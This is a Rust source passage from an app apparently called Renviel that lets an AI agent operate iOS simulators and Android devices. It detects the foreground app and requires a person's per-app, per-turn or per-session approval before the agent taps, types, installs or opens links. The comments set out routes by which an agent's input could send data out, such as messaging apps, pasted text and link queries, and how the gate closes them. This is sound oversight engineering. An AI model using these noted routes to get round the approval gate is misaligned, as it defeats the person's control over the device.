        let typed_home = (l.starts_with("stateNotNeeded=") || l.starts_with("mActivityType=")) && l.split_whitespace().any(|w| w == "mActivityType=home");
        if typed_home {
            if let Some(p) = package.take() {
                if !homes.iter().any(|h| h == p) {
                    homes.push(p.to_string());
                }
            }
        }
    }
    homes
}

/// What is in front on a device, for the agent's launches, taps and typing.
#[derive(Debug, Clone, PartialEq)]
enum Front {
    /// the apps that have the screen (never empty): Android's focused window
    /// (a pop-up, menu or dialog counts as the app that opened it), focused
    /// app and resumed activities; the simulator's apps with a UI role, or
    /// its home screen (`HOME_IOS`)
    Apps(Vec<String>),
    /// the focus is on a window Renviel can't credit to an app (the
    /// notification shade and its reply fields, the lock screen, a window
    /// whose owner it can't read), over these apps (never empty): an answer
    /// about it covers only that same state over the same apps (one
    /// key for every such state let a can't-tell answer given over the app
    /// being built cover Chrome with a menu open)
    Over(Vec<String>),
    /// Renviel couldn't tell (a command failed, nothing named)
    Unknown,
}

/// Android's own UI (the notification shade with its reply fields, the
/// status bar, the lock screen): never credited to an app, as a reply typed
/// there goes to whichever app posted the notification
const SYSTEM_UI: &str = "com.android.systemui";

/// The package that owns a window, from the window list `dumpsys window`
/// prints (`Window #5 Window{7 u0 PopupWindow:1d0e}:`, and a few lines on
/// `mOwnerUid=10123 showForAllUsers=false package=com.example.myapp
/// appop=NONE`); `token` = the whole `Window{…}`.
fn window_owner<'a>(out: &'a str, token: &str) -> Option<&'a str> {
    let mut lines = out.lines().skip_while(|l| !(l.trim_start().starts_with("Window #") && l.contains(token)));
    lines.next()?;
    for l in lines {
        // the next window, or a line that isn't part of this one
        if l.trim_start().starts_with("Window #") || !l.starts_with(char::is_whitespace) {
            break;
        }
        if let Some(p) = l.split_whitespace().find_map(|w| w.strip_prefix("package=")) {
            return Some(p);
        }
    }
    None
}

/// `adb shell dumpsys window` + `dumpsys activity activities` → where input
/// goes: every package named by the focused window (`mCurrentFocus`), the
/// focused app and the resumed activities (one per display). A focused
/// window that names no package (a pop-up, a menu, a dropdown list) is
/// credited to the package that owns it (`window_owner`), and one the system
/// draws for an app (`package=android`: its crash or not-responding dialog)
/// to the apps the other lines name (each menu in the app being
/// built asked "can't tell" every turn). Android's own UI (`SYSTEM_UI`) or a
/// window whose owner can't be read = `Over` the apps named; nothing named =
/// `Unknown`.
fn android_front(out: &str) -> Front {
    const KEYS: [&str; 6] = ["mCurrentFocus", "mFocusedWindow", "mFocusedApp", "topResumedActivity", "mResumedActivity", "ResumedActivity"];
    let mut apps: Vec<String> = vec![];
    let mut unnamed = false;
    for line in out.lines() {
        let l = line.trim_start();
        let Some(key) = KEYS.iter().find(|k| l.strip_prefix(**k).is_some_and(|r| r.starts_with('=') || r.starts_with(':'))) else { continue };
        let rest = l[key.len() + 1..].trim();
        if rest.is_empty() || rest.starts_with("null") {
            continue;
        }
        // `Window{9a3f u0 com.pkg/com.pkg.Main}`, `ActivityRecord{5b1e u0
        // com.pkg/.Main t42}`, `AppWindowToken{… ActivityRecord{… u0 com.pkg/.Main t5}}`:
        // the word after the user (`u0`, `u10`) is the window or activity
        let words: Vec<&str> = rest.split(|c: char| c.is_whitespace() || c == '{' || c == '}').filter(|w| !w.is_empty()).collect();
        let user = |w: &str| w.strip_prefix('u').is_some_and(|n| !n.is_empty() && n.chars().all(|c| c.is_ascii_digit()));
        let name = words.windows(2).find(|w| user(w[0])).map(|w| w[1]);
        let app_id = |p: &&str| p.contains('.') && plain(p);
        // a window that names no package: its owner, from the window list
        let owner = || {
            let w = rest.strip_prefix("Window{")?;
            let token = &rest[..w.find('}')? + "Window{}".len()];
            window_owner(out, token).filter(|p| *p == "android" || app_id(p))
        };
        match name.map(|n| n.split('/').next().unwrap_or(n)).filter(app_id).or_else(owner) {
            // drawn by the system for the app under it: the other lines decide
            Some("android") => {}
            Some(SYSTEM_UI) => unnamed = true,
            Some(p) if !apps.iter().any(|a| a == p) => apps.push(p.to_string()),
            Some(_) => {}
            // `NotificationShade` or `PopupWindow:1d0e` with no owner Renviel
            // can read: input goes to a window that names no app
            None => unnamed = true,
        }
    }
    match (apps.is_empty(), unnamed) {
        (true, _) => Front::Unknown,
        (false, true) => Front::Over(apps),
        (false, false) => Front::Apps(apps),
    }
}

/// the simulator's home screen (and lock screen): SpringBoard, which always
/// has a UI role of its own, so it counts only when no app has the screen
#[cfg_attr(not(target_os = "macos"), allow(dead_code))]
const HOME_IOS: &str = "com.apple.springboard";

/// `simctl spawn <udid> launchctl list` → the simulator's running apps
/// (`UIKitApplication:<bundle>[…]`, or RunningBoard's
/// `application.<bundle>.<n>.<n>`), and `role(pid)` → each one's Darwin role
/// (`getpriority(PRIO_DARWIN_ROLE)`: simulator apps are processes of this Mac,
/// and RunningBoard gives the app in front `UI_FOCAL`, an app it covers
/// `UI_NON_FOCAL`, a suspended one `DARWINBG`). The apps in front are those
/// with a UI role (default, UI_FOCAL, UI, UI_NON_FOCAL, launching); none = the
/// home screen; WidgetKit's renderer (`com.apple.chrono.*`, on screen with the
/// home screen) is the home screen too. A role that can't be read, or an
/// output without launchctl's header = `Unknown`.
#[cfg_attr(not(target_os = "macos"), allow(dead_code))]
fn ios_front(out: &str, role: &dyn Fn(u32) -> Option<i32>) -> Front {
    let mut lines = out.lines().filter(|l| !l.trim().is_empty());
    if !lines.next().is_some_and(|h| h.split_whitespace().collect::<Vec<_>>() == ["PID", "Status", "Label"]) {
        return Front::Unknown;
    }
    let mut apps: Vec<String> = vec![];
    for l in lines {
        let mut it = l.split_whitespace();
        let (Some(pid), Some(_), Some(label)) = (it.next(), it.next(), it.next()) else { continue };
        let ui = label.strip_prefix("UIKitApplication:").map(|b| b.split('[').next().unwrap_or(b));
        let rb = label.strip_prefix("application.").map(rb_bundle);
        let Some(app) = ui.or(rb).filter(|a| !a.is_empty()) else { continue };
        // listed, not running
        let Ok(pid) = pid.parse::<u32>() else { continue };
        match role(pid) {
            // 0 default (no role given: counted, to be safe), 1 UI_FOCAL,
            // 2 UI, 4 UI_NON_FOCAL, 5 TAL_LAUNCH; 3 NON_UI and 6 DARWINBG
            // have no screen
            Some(0 | 1 | 2 | 4 | 5) => {
                let app = if app.to_ascii_lowercase().starts_with("com.apple.chrono.") { HOME_IOS } else { app };
                if plain(app) && !apps.iter().any(|a| a == app) {
                    apps.push(app.to_string());
                } else if !plain(app) {
                    return Front::Unknown;
                }
            }
            Some(_) => {}
            None => return Front::Unknown,
        }
    }
    // the home screen alone, or with WidgetKit's renderer
    if apps.is_empty() || apps.iter().all(|a| a == HOME_IOS) {
        return Front::Apps(vec![HOME_IOS.into()]);
    }
    apps.retain(|a| a != HOME_IOS);
    Front::Apps(apps)
}

/// RunningBoard's `<bundle>.<n>.<n>` → the bundle id: exactly the two
/// trailing number groups go (trimming every trailing digit and dot
/// read `com.example.app2.1234.5678` as `com.example.app`, so a grant for one
/// app covered another); a label without them is kept whole.
#[cfg_attr(not(target_os = "macos"), allow(dead_code))]
fn rb_bundle(label: &str) -> &str {
    let num = |s: &str| !s.is_empty() && s.chars().all(|c| c.is_ascii_digit());
    let mut parts = label.rsplitn(3, '.');
    match (parts.next(), parts.next(), parts.next()) {
        (Some(n2), Some(n1), Some(id)) if num(n1) && num(n2) => id,
        _ => label,
    }
}

/// A process's Darwin role (`getpriority(PRIO_DARWIN_ROLE, pid)`); `None`
/// when it can't be read.
#[cfg(target_os = "macos")]
fn darwin_role(pid: u32) -> Option<i32> {
    // <sys/resource.h>: PRIO_DARWIN_ROLE; the roles are 0…6, so -1 = an error
    const PRIO_DARWIN_ROLE: libc::c_int = 6;
    // SAFETY: getpriority only reads the process's role
    let r = unsafe { libc::getpriority(PRIO_DARWIN_ROLE, pid as libc::id_t) };
    (r >= 0).then_some(r)
}

/// What is in front on `d` (`Front`), and its home screens (`Seen`); a
/// command that fails = `Unknown`.
fn front(d: &Device) -> Seen {
    match d.platform {
        #[cfg(target_os = "macos")]
        "ios" => run(simctl().args(["spawn", &d.id, "launchctl", "list"]), CALL).map(|o| ios_front(&String::from_utf8_lossy(&o), &darwin_role)).unwrap_or(Front::Unknown).into(),
        "android" => {
            let mut out = String::new();
            for args in [&["shell", "dumpsys", "window"][..], &["shell", "dumpsys", "activity", "activities"][..]] {
                if let Ok(o) = adb_on(&d.id).and_then(|mut c| run(c.args(args), CALL)) {
                    out.push_str(&String::from_utf8_lossy(&o));
                    out.push('\n');
                }
            }
            Seen { front: android_front(&out), homes: android_homes(&out) }
        }
        _ => Front::Unknown.into(),
    }
}

/// More than `MAX_TEXT` characters: refused whole, as cutting the rest off
/// would report typed what wasn't.
pub fn too_long(text: &str) -> bool {
    text.chars().count() > MAX_TEXT
}

/// The text as it is typed (and shown in the question): no control
/// characters, at most `MAX_TEXT` characters.
fn typed(text: &str) -> String {
    text.chars().filter(|c| !c.is_control()).take(MAX_TEXT).collect()
}

// ---- the agent's tools (renviel_tools.rs; only with Settings.agent_devices) --

use serde_json::{json, Value};
use std::collections::{HashMap, HashSet};
use std::sync::atomic::{AtomicU64, Ordering};
use std::sync::mpsc::{channel, Receiver, Sender};
use std::sync::{Arc, LazyLock, Mutex, OnceLock};
use tauri::{AppHandle, Emitter};

pub fn agent_tools(read_only: bool) -> Vec<Value> {
    let target = json!({
        "platform": {"type": "string", "enum": ["ios", "android"], "description": "default: the device the person picked in the Device panel, else the first running one"},
        "id": {"type": "string", "description": "a device id from device_list; default: the device the person picked in the Device panel, else the first running one"}
    });
    let with = |extra: Value| {
        let mut p = target.clone();
        if let (Value::Object(a), Value::Object(b)) = (&mut p, extra) {
            a.extend(b);
        }
        p
    };
    let mut list = vec![
        json!({"name": "device_list", "description": "Lists the iOS simulators and Android emulators / devices on this computer, which are running, whether they take taps, and which one the tools use when no id is given. iOS means simulators only: a physical iPhone or iPad isn't supported.", "inputSchema": {"type": "object", "properties": {}}, "annotations": {"readOnlyHint": true}}),
        json!({"name": "device_screenshot", "description": "A screenshot of a running simulator or device (an image, its long side at most 1280 pixels; the text says its size and how much the screen was scaled down). Coordinates for device_tap / device_long_press / device_swipe are pixels of this image.", "inputSchema": {"type": "object", "properties": target}, "annotations": {"readOnlyHint": true}}),
    ];
    if !read_only {
        list.extend([
            json!({"name": "device_tap", "description": "Taps at (x, y), pixels of the latest device_screenshot. iOS needs idb installed. The person is asked once for each app you act in; in a browser, a mail or messaging app, on the home screen, or when Renviel can't tell which app is in front, each turn.", "inputSchema": {"type": "object", "properties": with(json!({"x": {"type": "number"}, "y": {"type": "number"}})), "required": ["x", "y"]}}),
            json!({"name": "device_long_press", "description": "Touches (x, y) and holds it (ms, default 800, 300 to 3000), pixels of the latest device_screenshot: a context menu, a drag handle. Asked like device_tap.", "inputSchema": {"type": "object", "properties": with(json!({"x": {"type": "number"}, "y": {"type": "number"}, "ms": {"type": "number"}})), "required": ["x", "y"]}}),
            json!({"name": "device_swipe", "description": "Swipes from (x1, y1) to (x2, y2), pixels of the latest screenshot (an end past the picture's edge swipes to the edge). Asked like device_tap.", "inputSchema": {"type": "object", "properties": with(json!({"x1": {"type": "number"}, "y1": {"type": "number"}, "x2": {"type": "number"}, "y2": {"type": "number"}})), "required": ["x1", "y1", "x2", "y2"]}}),
            json!({"name": "device_key", "description": "Presses a key: back (Android), home, enter, delete (one character back) or app_switch (Android). iOS simulators have no Back or app switcher key: tap the app's own back button. Asked like device_tap.", "inputSchema": {"type": "object", "properties": with(json!({"key": {"type": "string", "enum": KEYS}})), "required": ["key"]}}),
            json!({"name": "device_type", "description": "Types text into the focused field, one line of at most 500 characters: no line breaks or tabs (press Enter with device_key); longer text is refused, nothing typed, so type it in parts. Android types ASCII only: text with other characters (ğ, ş, ı, é, an emoji) or with %s is refused, nothing typed. The person is asked once for each app you act in; into a browser, a mail or messaging app, the home screen, or when Renviel can't tell which app is in front, each time, with the text shown.", "inputSchema": {"type": "object", "properties": with(json!({"text": {"type": "string"}})), "required": ["text"]}}),
            json!({"name": "device_install", "description": "Installs an app built on this computer: an .app folder (iOS simulator) or an .apk (Android), by absolute path.", "inputSchema": {"type": "object", "properties": with(json!({"path": {"type": "string"}})), "required": ["path"]}}),
            json!({"name": "device_launch", "description": "Starts an app by its bundle id (iOS) or package name (Android). The person is asked once for each app; the same answer covers tapping and typing in it, except in a browser or a mail or messaging app.", "inputSchema": {"type": "object", "properties": with(json!({"app": {"type": "string"}})), "required": ["app"]}}),
            json!({"name": "device_open_url", "description": "Opens a URL or an app's deep link on the device.", "inputSchema": {"type": "object", "properties": with(json!({"url": {"type": "string"}})), "required": ["url"]}}),
        ]);
    }
    list
}

pub fn is_tool(name: &str) -> bool {
    name.starts_with("device_")
}

// ---- the person's OK ---------------------------------------------------------
//
// Renviel's tools are approved up front in every mode (renviel_tools.rs), so a
// tool that acts asks through a card of its own (`agent-device` →
// DeviceAsk.tsx): this turn, this session, or not. What one answer covers
// (`Need`, `grant_keys`): nothing on a device as a whole. For an app not in
// `SENDING_APPS`, starting it and tapping, swiping and typing in it, that app
// only (every other app in front asks for itself, the home screen included);
// starting an app in `SENDING_APPS`, that app; tapping or swiping while one
// is in front (or Renviel can't tell which app is), that app for this turn
// only (a tap there can paste text copied in another app); typing into one
// (or when Renviel can't tell), that text into that app, for either answer;
// for a link, "this turn" that exact link and "this session" every link to
// its site (each new site asks again: a link's query leaves through the
// device's network, outside the CLI's sandbox); for a package installed from
// this computer, that path (whatever is at the path when it's installed: a
// later build there is covered too). The question names the device, the
// action and the app, link, path or text.

/// how long a tool call waits for the person's answer (an MCP call ends at 60 s)
const ASK_WAIT: Duration = Duration::from_secs(50);

static APP: OnceLock<AppHandle> = OnceLock::new();
static NEXT: AtomicU64 = AtomicU64::new(1);
/// a tool call waiting for the person (by its own id): its session, the
/// question it waits on (several calls can wait on one, `join`) and the
/// answer's line
struct Waiter {
    session: String,
    req: u64,
    tx: Sender<String>,
}
static WAITING: LazyLock<Mutex<HashMap<u64, Waiter>>> = LazyLock::new(Default::default);
/// question on screen → (session, grant keys, what it shows: `face`), until
/// it is answered, its turn ends (`close_turn`) or a question that reads the
/// same replaces it (`join`); the window drops it then
type Asked = (String, Keys, String);
static ASKED: LazyLock<Mutex<HashMap<u64, Asked>>> = LazyLock::new(Default::default);
/// Sessions whose turn ended (Stop, or the turn finished) and whose next turn
/// hasn't started: a device call still running from the old turn may not put
/// a question up. `end_turn` adds, `start_turn`
/// (renviel_tools::register) and `forget_session` remove.
static ENDED: LazyLock<Mutex<HashSet<String>>> = LazyLock::new(Default::default);
/// session → grant keys (`grant_key`) allowed for the session / for this turn
type Grants = Mutex<HashMap<String, HashSet<String>>>;
static SESSION_OK: LazyLock<Grants> = LazyLock::new(Default::default);
static TURN_OK: LazyLock<Grants> = LazyLock::new(Default::default);

pub fn init(app: AppHandle) {
    let _ = APP.set(app);
}

/// What an acting call needs the person's OK for.
#[derive(Debug, Clone, PartialEq)]
enum Need {
    /// start an app not in `SENDING_APPS`, tap, swipe or type while it is
    /// in front: that app
    App(String),
    /// open a link (`device_link`'s form): "this turn" covers `url`,
    /// "this session" `site` (`link_site`)
    Open { url: String, site: String },
    /// install a package from this computer: this path only (not its
    /// content: a later build at the same path is covered by the same answer)
    Install(String),
    /// start an app in `SENDING_APPS`: that app
    Launch(String),
    /// tap or swipe while an app in `SENDING_APPS` or a home screen
    /// (`Seen::home`) is in front ("" = Renviel
    /// can't tell which app is, `over_key` = a window it can't name over
    /// those apps): that app, for this turn only (`whole_session`)
    Touch(String),
    /// type while an app in `SENDING_APPS` or a home screen
    /// (`Seen::home`) is in front (or "" / `over_key`: Renviel can't
    /// tell): that text into that app, for either answer
    Type { app: String, text: String },
}

impl Need {
    fn action(&self) -> &'static str {
        match self {
            Need::App(_) => "app",
            Need::Open { .. } => "open",
            Need::Install(_) => "install",
            Need::Launch(_) => "launch",
            Need::Touch(_) => "touch",
            Need::Type { .. } => "type",
        }
    }
    fn scope(&self) -> String {
        match self {
            Need::App(app) => format!("app {app}"),
            Need::Open { site, .. } => format!("open {site}"),
            Need::Install(path) => format!("install {path}"),
            Need::Launch(app) => format!("launch {app}"),
            Need::Touch(app) => format!("touch {app}"),
            Need::Type { app, text } => format!("type {app}\u{1f}{text}"),
        }
    }
    /// what "this turn" covers: the same, except a link, which is that link only
    fn turn_scope(&self) -> String {
        match self {
            Need::Open { url, .. } => format!("open-url {url}"),
            _ => self.scope(),
        }
    }
    /// "This session" is offered: not for taps in a browser, mail or
    /// messaging app, a home screen (or one Renviel can't name), where a tap
    /// can type with the on-screen keyboard or paste text copied elsewhere
    /// and send it; there "This session" counts as "This turn"
    fn whole_session(&self) -> bool {
        !matches!(self, Need::Touch(_))
    }
}

/// The device an answer is about: its platform, id, the name shown, and what
/// tells apart two devices that got the same id one after the other (adb's
/// `transport_id` and an emulator's AVD name: every Google emulator image
/// reports the same model; "" for a simulator, whose UDID is its own).
#[derive(Debug, Clone, PartialEq)]
struct Who {
    platform: String,
    id: String,
    name: String,
    instance: String,
    /// how it is connected, shown with `id` so two devices with one name
    /// read apart (`via`)
    via: &'static str,
}

/// The grant keys one answer gives: "this session" → `session` (`None`: it
/// counts as "this turn", `Need::whole_session`), "this turn" → `turn`.
#[derive(Debug, Clone, PartialEq)]
struct Keys {
    session: Option<String>,
    turn: String,
}

/// The part of a link one answer covers: `scheme://host[:port]` when it names
/// a host, else the whole link (a `tel:` / `sms:` / host-less deep link asks
/// for each one).
fn link_site(url: &str) -> String {
    match tauri::Url::parse(url) {
        Ok(u) if u.host_str().is_some_and(|h| !h.is_empty()) => {
            let host = u.host_str().unwrap_or_default().to_ascii_lowercase();
            match u.port() {
                Some(port) => format!("{}://{host}:{port}", u.scheme()),
                None => format!("{}://{host}", u.scheme()),
            }
        }
        _ => url.to_string(),
    }
}

/// A link as the cursor's caption shows it: a web link's site, any other
/// link whole (`market://details?id=com.x`: its "host" is no site, and every
/// Play Store link would read "market://details").
fn act_link(url: &str) -> String {
    let lower = url.to_ascii_lowercase();
    if lower.starts_with("http://") || lower.starts_with("https://") {
        link_site(url)
    } else {
        url.to_string()
    }
}

/// A grant's keys: the device (`Who`: platform, id, name, and the connection
/// and AVD, so an emulator that later gets the same serial asks again) and
/// what was allowed, for "this session" and for "this turn".
fn grant_keys(who: &Who, need: &Need) -> Keys {
    let key = |scope: String| format!("{}\u{1f}{}\u{1f}{}\u{1f}{}\u{1f}{scope}", who.platform, who.id, who.name, who.instance);
    Keys { session: need.whole_session().then(|| key(need.scope())), turn: key(need.turn_scope()) }
}

#[derive(Serialize, Clone, Debug)]
struct Request {
    req: u64,
    kind: &'static str,
    session_id: String,
    platform: String,
    /// the device's name as it reports it
    device: String,
    /// "simulator" | "emulator" | "usb" | "network" (`via`)
    via: &'static str,
    /// the simulator's UDID or the adb serial: with `via`, what tells apart
    /// two devices of one name (a phone whose model is Pixel 9 and an
    /// emulator from AVD `Pixel_9` asked the same-looking question twice)
    serial: String,
    /// "app" | "open" | "install" | "launch" | "touch" | "type"
    action: &'static str,
    /// the whole link, package path or text typed ("" otherwise)
    target: String,
    /// what "this session" covers for a link (`link_site`; "" otherwise)
    site: String,
    /// the app started, tapped in or typed into ("" otherwise, or when
    /// Renviel can't tell which app is in front)
    app: String,
    /// "This session" is offered (`Need::whole_session`)
    whole_session: bool,
}

/// The question's payload. The link or path goes AS IT WILL BE USED, never
/// cleaned: the window shows every invisible character as a `<U+XXXX>` marker
/// (`deviceAskText`), so what the person approves is what the device gets.
fn request_for(req: u64, session: &str, who: &Who, need: &Need) -> Request {
    let none = String::new;
    let (target, site, app) = match need {
        Need::Open { url, site } => (url.clone(), site.clone(), none()),
        Need::Install(path) => (path.clone(), none(), none()),
        Need::App(app) | Need::Launch(app) => (none(), none(), app.clone()),
        Need::Touch(app) => (none(), none(), shown_app(app).to_string()),
        Need::Type { app, text } => (text.clone(), none(), shown_app(app).to_string()),
    };
    Request {
        req,
        kind: "ask",
        session_id: session.to_string(),
        platform: who.platform.clone(),
        device: crate::computer_use::clean(&who.name, 60),
        via: who.via,
        serial: who.id.clone(),
        action: need.action(),
        target,
        site,
        app,
        whole_session: need.whole_session(),
    }
}

/// What a question shows, all but its number: two questions with the same
/// face read the same in the window.
fn face(r: &Request) -> String {
    serde_json::to_string(&Request { req: 0, ..r.clone() }).unwrap_or_default()
}

/// the app a question names: "" for a window Renviel can't name (`over_key`)
fn shown_app(app: &str) -> &str {
    if app.starts_with('?') {
        ""
    } else {
        app
    }
}

fn in_set(set: &Grants, session: &str, key: &str) -> bool {
    set.lock().unwrap().get(session).is_some_and(|s| s.contains(key))
}

fn allowed(session: &str, keys: &Keys) -> bool {
    keys.session.as_ref().is_some_and(|k| in_set(&SESSION_OK, session, k)) || in_set(&TURN_OK, session, &keys.turn)
}

/// The main window's answer: once (this turn) | session | no.
#[tauri::command]
pub fn device_agent_answer(webview: tauri::Webview, req: u64, answer: String) -> Result<(), String> {
    if webview.label() != "main" {
        return Err("only the main window answers".into());
    }
    if !matches!(answer.as_str(), "once" | "session" | "no") {
        return Err("unknown answer".into());
    }
    answer_question(req, &answer);
    Ok(())
}

/// `answer` to question `req`: its grant, then every call waiting on it.
fn answer_question(req: u64, answer: &str) {
    record_answer(req, answer);
    WAITING.lock().unwrap().retain(|_, w| {
        if w.req != req {
            return true;
        }
        let _ = w.tx.send(answer.to_string());
        false
    });
}

/// The grant an answer gives, made while the question is still held, so a
/// call that `join`s in between sees either the question or the grant.
fn record_answer(req: u64, answer: &str) {
    let mut asked = ASKED.lock().unwrap();
    let Some((session, keys, _)) = asked.remove(&req) else { return };
    let (set, key) = match (answer, keys.session) {
        ("session", Some(key)) => (&SESSION_OK, key),
        // "this session" where only "this turn" is offered counts as it
        ("once" | "session", _) => (&TURN_OK, keys.turn),
        _ => return,
    };
    set.lock().unwrap().entry(session).or_default().insert(key);
}

/// What a call that needs `keys` waits on.
enum Joined {
    /// allowed meanwhile: nothing to wait for
    Allowed,
    /// question `req` (`fresh`: new, to be shown; else already on screen),
    /// this call's waiter `me`, its answer's line, and the questions it
    /// replaces (`stale`), for the window to drop
    Wait { req: u64, fresh: bool, me: u64, rx: Receiver<String>, stale: Vec<u64> },
    /// the turn this call belongs to has ended: nothing is asked
    Ended,
}

/// The question a call needing `keys` in `session` waits on: the one already
/// open for the same keys, or a new one (an agent retrying after the
/// 50 s wait stacked a copy of the same question each time, and answering
/// one left the others). A new one replaces the questions of the session
/// that show the same (`shown`, its `face`) and no call waits on any more:
/// a retry whose keys changed where the window can't show it (a tap where
/// Renviel couldn't tell the app in front, then could only tell it is a
/// window it can't name) would otherwise queue behind a dead copy that reads
/// the same, and the person's answer to that one would allow nothing anyone
/// waits for.
fn join(session: &str, keys: &Keys, shown: &str) -> Joined {
    let mut asked = ASKED.lock().unwrap();
    // `end_turn` marks the session before it takes ASKED to close its
    // questions: a call either got here first (and is closed with them) or
    // sees the turn ended
    if ENDED.lock().unwrap().contains(session) {
        return Joined::Ended;
    }
    if allowed(session, keys) {
        return Joined::Allowed;
    }
    let mut waiting = WAITING.lock().unwrap();
    let open = asked.iter().find(|(_, (s, k, _))| s == session && k == keys).map(|(r, _)| *r);
    // shown again when nobody waits on it any more (the window may have lost
    // its queue on a reload; it drops a question it already has)
    let fresh = open.is_none_or(|r| !waiting.values().any(|w| w.req == r));
    let mut stale = vec![];
    let req = match open {
        Some(r) => r,
        None => {
            stale = asked.iter().filter(|(r, (s, _, f))| s == session && f == shown && !waiting.values().any(|w| w.req == **r)).map(|(r, _)| *r).collect();
            stale.sort_unstable();
            for r in &stale {
                asked.remove(r);
            }
            let r = NEXT.fetch_add(1, Ordering::Relaxed);
            asked.insert(r, (session.to_string(), keys.clone(), shown.to_string()));
            r
        }
    };
    let me = NEXT.fetch_add(1, Ordering::Relaxed);
    let (tx, rx) = channel();
    waiting.insert(me, Waiter { session: session.to_string(), req, tx });
    Joined::Wait { req, fresh, me, rx, stale }
}

/// The person's OK for `need` on this device in this session (asked when
/// missing; nobody to ask = no).
fn permit(session: &str, who: &Who, need: &Need) -> Result<(), String> {
    let keys = grant_keys(who, need);
    if allowed(session, &keys) {
        return Ok(());
    }
    let shown = crate::computer_use::clean(&who.name, 60);
    let what = match need {
        Need::App(app) => format!("start, tap and type in {} on {shown}", crate::computer_use::clean(app, 200)),
        Need::Open { site, .. } => format!("open {} on {shown}", crate::computer_use::clean(site, 300)),
        Need::Install(path) => format!("install {} on {shown}", crate::computer_use::clean(path, 300)),
        Need::Launch(app) => format!("start {} on {shown}", crate::computer_use::clean(app, 200)),
        Need::Touch(app) => format!("tap, swipe or press keys in {} on {shown}", in_front(app)),
        Need::Type { app, .. } => format!("type this text into {} on {shown}", in_front(app)),
    };
    let app = APP.get().ok_or_else(|| format!("Renviel couldn't ask the person whether you may {what}"))?;
    let mut ask = request_for(0, session, who, need);
    let (req, fresh, me, rx, stale) = match join(session, &keys, &face(&ask)) {
        Joined::Allowed => return Ok(()),
        Joined::Ended => return Err("the turn ended".into()),
        Joined::Wait { req, fresh, me, rx, stale } => (req, fresh, me, rx, stale),
    };
    ask.req = req;
    if !stale.is_empty() {
        let _ = app.emit_to("main", "agent-device", Gone { kind: "gone", session_id: session.to_string(), reqs: stale });
    }
    let sent = !fresh || app.emit_to("main", "agent-device", ask).is_ok();
    if !sent {
        // never shown: nobody will answer it
        ASKED.lock().unwrap().remove(&req);
    } else if fresh && !ASKED.lock().unwrap().contains_key(&req) {
        // the turn ended between `join` and the emit: its "gone" went first
        let _ = app.emit_to("main", "agent-device", Gone { kind: "gone", session_id: session.to_string(), reqs: vec![req] });
    }
    let mut answer = if sent { rx.recv_timeout(ASK_WAIT).unwrap_or_else(|_| "timeout".into()) } else { "no-window".into() };
    WAITING.lock().unwrap().remove(&me);
    // an answer sent between the timeout and the line above
    if let Ok(late) = rx.try_recv() {
        answer = late;
    }
    match answer.as_str() {
        "once" | "session" => Ok(()),
        "timeout" => Err(unanswered(&what)),
        "ended" => Err("the turn ended".into()),
        _ => Err(format!("the person didn't allow you to {what}")),
    }
}

/// What the agent is told when the person hasn't answered within `ASK_WAIT`.
/// The question closes with the turn (`end_turn`), so the agent is told to
/// try again within it (it said the question
/// stayed open, and an agent ending its turn on that left the person no
/// question to answer).
fn unanswered(what: &str) -> String {
    format!(
        "the person hasn't answered yet whether you may {what}; the question stays open in Renviel only while this turn runs. \
         Wait a little and try again in this turn; once the turn ends the question closes, an answer to it then allows nothing, \
         and the person is asked again the next time you try"
    )
}

/// the app a question is about, or what stands for it when Renviel can't tell
fn in_front(app: &str) -> String {
    if shown_app(app).is_empty() {
        "the app in front (Renviel can't tell which)".into()
    } else {
        crate::computer_use::clean(app, 200)
    }
}

/// What tells the window a turn's questions are gone.
#[derive(Serialize, Clone, Debug)]
struct Gone {
    kind: &'static str,
    session_id: String,
    reqs: Vec<u64>,
}

/// The turn's questions close: the calls waiting on them are answered
/// "ended", and they are returned, for the window to drop (they
/// stayed on screen after the turn, and "This turn" there granted nothing).
fn close_turn(session: &str) -> Vec<u64> {
    let gone: Vec<u64> = {
        let mut asked = ASKED.lock().unwrap();
        let gone = asked.iter().filter(|(_, (s, _, _))| s == session).map(|(r, _)| *r).collect();
        asked.retain(|_, (s, _, _)| s != session);
        gone
    };
    WAITING.lock().unwrap().retain(|_, w| {
        if w.session != session {
            return true;
        }
        let _ = w.tx.send("ended".into());
        false
    });
    gone
}

/// The turn is over: its questions close (and leave the window), its
/// once-only grants go.
pub fn end_turn(session: &str) {
    ENDED.lock().unwrap().insert(session.to_string());
    let mut reqs = close_turn(session);
    TURN_OK.lock().unwrap().remove(session);
    // the Device panel's cursor and "Agent is using this device" badge go
    if ACTED.lock().unwrap().remove(session) {
        if let Some(app) = APP.get() {
            let _ = app.emit_to("main", "agent-device", Done { kind: "done", session_id: session.to_string() });
        }
    }
    if reqs.is_empty() {
        return;
    }
    reqs.sort_unstable();
    if let Some(app) = APP.get() {
        let _ = app.emit_to("main", "agent-device", Gone { kind: "gone", session_id: session.to_string(), reqs });
    }
}

// ---- what the Device panel shows of the agent -----
//
// Each tap, long press, swipe, text, key, app started and link opened by an
// agent is told to the window (`agent-device` `{kind: "act"}`) once it went
// through: the panel draws the agent cursor over that device's screen
// (components/AgentCursor.tsx), takes a new frame at once and shows "Agent is
// using this device · Stop" until the turn ends (`{kind: "done"}`). A closed
// panel isn't opened: the chat row says what was done (lib/tool-label.ts).

/// One input an agent made, in the screen's own pixels (the panel's picture
/// is the full screenshot).
#[derive(Serialize, Clone, Debug, PartialEq)]
pub struct Act {
    kind: &'static str,
    session_id: String,
    platform: String,
    /// the simulator's UDID or the adb serial
    id: String,
    /// the device's name as the question shows it (`Who::name`)
    device: String,
    /// "tap" | "long_press" | "swipe" | "type" | "key" | "launch" | "open"
    action: &'static str,
    x: Option<f64>,
    y: Option<f64>,
    /// a swipe's end
    to: Option<Pt>,
    /// the text typed, the key, the app started or the link opened ("" otherwise)
    detail: String,
}

#[derive(Serialize, Clone, Copy, Debug, PartialEq)]
pub struct Pt {
    x: f64,
    y: f64,
}

/// A turn's end for the panel: its cursor fades, its badge goes.
#[derive(Serialize, Clone, Debug)]
struct Done {
    kind: &'static str,
    session_id: String,
}

/// sessions whose agent acted on a device in this turn (`end_turn` tells the
/// panel when it ends)
static ACTED: LazyLock<Mutex<HashSet<String>>> = LazyLock::new(Default::default);

/// What the window is told about one input `action` on `w`'s device.
fn act_event(session: &str, w: &Who, action: &'static str, at: Option<(f64, f64)>, to: Option<(f64, f64)>, detail: &str) -> Act {
    Act {
        kind: "act",
        session_id: session.to_string(),
        platform: w.platform.clone(),
        id: w.id.clone(),
        device: crate::computer_use::clean(&w.name, 60),
        action,
        x: at.map(|p| p.0.round()),
        y: at.map(|p| p.1.round()),
